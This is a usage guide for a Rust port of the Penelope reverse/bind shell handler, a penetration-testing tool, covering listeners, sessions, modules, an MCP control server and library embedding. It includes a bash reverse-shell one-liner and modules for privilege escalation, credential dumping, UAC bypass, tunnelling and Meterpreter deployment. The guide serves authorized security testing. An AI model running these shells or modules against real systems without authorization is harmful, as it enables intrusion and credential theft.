# Usage guide for the Rust rewrite

This guide is a task-oriented companion to [README.md](/README.md). Use
`README.md` for the full CLI flag table, `PARITY.md` for the complete
parity checklist, and `AGENTS.md` for architecture and extension points.

## Build and run

Requirements: Rust 1.85+ (tested with Rust 1.101).

```bash
cargo build --release
```

- Binary: `target/release/penelope` on Linux/macOS,
  `target/release/penelope.exe` on Windows.
- No Python is required on the operator host. The target-side PTY agent
  is embedded in the binary and deploys in band, so targets need a
  Python interpreter but no Rust runtime.

```bash
cargo run -p penelope --bin penelope
# or run the release binary:
target/release/penelope
```

## Core workflows

### Reverse listener

```bash
penelope                # default 0.0.0.0:4444
penelope -p 5555
penelope -p 4444,5555
penelope -i eth0 -p 5555
penelope -a            # print payloads when listeners start
```

On a target (authorized testing only), fire a reverse shell back:

```bash
bash -i >& /dev/tcp/127.0.0.1/4444 0>&1
```

### Bind shell

```bash
penelope -c target -p 3333
```

### Jump endpoint

```bash
penelope -j target
```

### SSH reverse shell

Spawns the system `ssh` binary:

```bash
penelope ssh user@target
penelope -p 5555 ssh user@target
penelope -i eth0 -p 5555 -- ssh -l user -p 2222 target
```

### HTTP file server

```bash
penelope -s file.txt
penelope -s /path/to/dir
penelope -s a.sh b.elf notes.txt
penelope -s . -p 80
penelope -s secret.txt -prefix xk9
penelope -s -u -ud /tmp/loot
```

### MCP server

Local HTTP JSON-RPC server with a bearer token; config persisted in
`~/.penelope/mcp.json` with mode 0600:

```bash
penelope --mcp
penelope --mcp --mcp-host 127.0.0.1 --mcp-port 9000 --mcp-token secret
```

### Other modes

- `-M` starts in the Main Menu without a listener.
- `-l` lists interfaces.
- `-v` prints the version.
- `-cu` checks the health of all hardcoded module URLs.
- `--no-disk` keeps all state in an ephemeral directory.
- `-O` enables OSCP-safe mode (disables `meterpreter`, `traitor`,
  `ngrok`).
- `-N` simulates missing target binaries.

## Session lifecycle

### Attach

When a listener accepts a connection or a bind shell connects, Penelope
probes the remote shell, determines the platform, and upgrades to a PTY
through the embedded Python agent when available. The session is
attached automatically unless `-C` is passed.

### Detach keys

| Session type | Detach key |
|---|---|
| PTY (Python agent) | `F12` (configurable with `options.escape` in `peneloperc`) |
| Readline | `Ctrl-D` |
| Raw | `Ctrl-C` |

After detaching, return to the session with `interact <id>` from the
Main Menu.

### Read / raw / readline modes

- **Readline**: shell output is relayed and input is line-based.
- **Raw**: input is forwarded byte-for-byte.
- **PTY**: full terminal relay with resize and escape-sequence
  handling.

## Main Menu

The menu supports TAB completion, prefix resolution, and short aliases:

- `i 1` for `interact 1`
- `.` for `dir`
- `q` for `exit`
- `help`, `help <command>`, `help -a`
- `history` and `!N` recall
- `SET` (option get/set)
- `reload` (re-read `peneloperc`)
- `DEBUG` (state inspection console)
- `modules` (list)
- `run <module>` (execute)
- `exit` / `quit` / `q` / `Ctrl-D`

### Commands

`run`, `upload`, `download`, `open`, `maintain`, `spawn`, `upgrade`,
`exec`, `script`, `portfwd`, `sessions`, `use`, `interact`, `kill`,
`dir`/`.`, `listeners`, `payloads`, `connect`, `Interfaces`, `help`,
`modules`, `history`, `cd`, `lcd`, `reset`, `SET`, `DEBUG`, `exit`.

Use `help <command>` for argument syntax. `portfwd` local forwarding is
parsed but reported unavailable in this build (see `PARITY.md`).

## Modules

All 17 modules download the tool from its official upstream repository
at run time on the operator machine and transfer it to the target.
Nothing is bundled.

| Module | Purpose |
|---|---|
| `upload_privesc_scripts` | Upload local privesc scripts |
| `peass_ng` | Linux privilege escalation assessment |
| `lse` | Linux privilege escalation enumeration |
| `linuxexploitsuggester` | Suggest exploits for local kernel |
| `traitor` | Windows privilege escalation assessment |
| `upload_local_exploits` | Upload a local exploits directory |
| `upload_potato` | Upload Potato local privesc |
| `upload_credump_scripts` | Upload credential dumping helpers |
| `upload_ad_scripts` | Upload Active Directory tooling |
| `ligolo` | Ligolo-ng network tunneling |
| `chisel` | Chisel network tunneling |
| `ngrok` | Ngrok cloud tunneling (`run ngrok <authtoken> <tcp_port>`) |
| `uac` | UAC bypass helper |
| `linux_procmemdump` | Linux process memory dump (`run linux_procmemdump <PID>`) |
| `panix` | PANIX Windows exploitation helper |
| `meterpreter` | msfvenom Meterpreter (OSCP-safe disabled) |
| `cleanup` | Remove deployed tools |

- OSCP-safe mode (`-O`) disables `meterpreter`, `traitor`, `ngrok`.
- `penelope -cu` verifies all 49 hardcoded module URLs return HTTP 200.
- `upload_local_exploits` takes a local directory as an argument.

## rc file

`~/.penelope/peneloperc` is created with mode 0600 if missing. The
loader refuses files not owned by the current user/root or
group/world writable.

Supported examples:

```python
options.default_listener_port = 9999
options.ports = 80,443,445,4444
options.interface = 'tun0'
options.upload_random_suffix = True
options.download_folder = '.'
options.escape = {'sequence': b'\x10', 'key': 'Ctrl+P'}
paint._colors['blue'] = 136
```

Python class-based custom `Module` definitions in the rc file are not
executed in this Rust build. Use the Rust `Module` trait and registry
(see `AGENTS.md`) to add modules.

## Session logs

- Base directory: `~/.penelope` (or the ephemeral `--no-disk` directory).
- Per-session logs:
  `~/.penelope/sessions/<host>~<ip>-<system>-<arch>/<timestamp>-<user>.log`.
- Timestamps: `YYYY-MM-DD HH:MM:SS:`, colored magenta unless `-CT`.
- `-T` disables timestamps.
- `-L` disables session logs.
- Target history is disabled by default (`HISTFILE=/dev/null`); `-H`
  keeps it.
- Alternate-buffer escape sequences are stripped from logs by a
  streaming sanitizer.

## Library embedding

Add a dependency on `penelope-core`:

```rust
use penelope_core::{Options, Penelope};

fn main() -> Result<(), Box<dyn std::error::Error>> {
    let options = Options::new(false)?;
    let mut penelope = Penelope::new(options)?;
    penelope.listener("0.0.0.0", Some(4444))?;
    // penelope.connect("127.0.0.1", 5555)?;
    // penelope.adopt_stream(socket, "ip", 0)?;
    penelope.start()?;
    Ok(())
}
```

Runnable examples:

```bash
cargo run -p penelope-core --example exploit_reverse
cargo run -p penelope-core --example exploit_bind
cargo run -p penelope-core --example exploit_socket_reuse
```

The `App` context is public for embedders that need to drive one
event-loop step at a time (`App::step`).

## Platform notes

- Host: Linux, macOS, Windows.
- Target: Unix-like shells are supported as remote shells.
- Windows hosts use one dedicated console input reader thread; it posts
  into a bounded channel and wakes the poller through a `mio::Waker`.
- The target-side agent remains Python, embedded and compressed, so
  no Rust runtime is required on targets.

## Parity gaps

For the full checklist, see [PARITY.md](/PARITY.md). Notable gaps in
this build:

- Standalone Python fallback for targets without Python is not
  implemented.
- `portfwd` local port forwarding is not implemented.
- Windows target upload/folder transfer is not implemented.
- `options.upload_random_suffix` is parsed but not applied.
- Auto-maintain respawns on session death are not fully wired.
- Module `on_session_end` hook dispatch is not wired.
- Python class-based custom modules cannot run.
- `DEBUG` opens a fixed state-inspection console.
- Output is ASCII-only by design.
- `paint._colors` overrides are accepted but the built-in palette is
  kept.
- The menu uses a non-blocking in-process line editor, not GNU
  readline.
- RTT/jitter signal sampling is not implemented.

## Security

- Terminal escape sequences from remote systems are relayed directly
  to your terminal emulator. Use a terminal with appropriate security
  settings.
- Session logs may contain credentials; use `-L` when not required.
- Reverse and bind shell connections are not encrypted.
- The MCP server grants full control over active sessions to any
  client with the bearer token; it binds to `127.0.0.1` by default,
  compares tokens in constant time, restricts localhost Origin headers,
  and stores the config with mode 0600 on Unix.
- File server upload filenames are reduced to a basename, and served
  paths are canonicalized inside the served item.
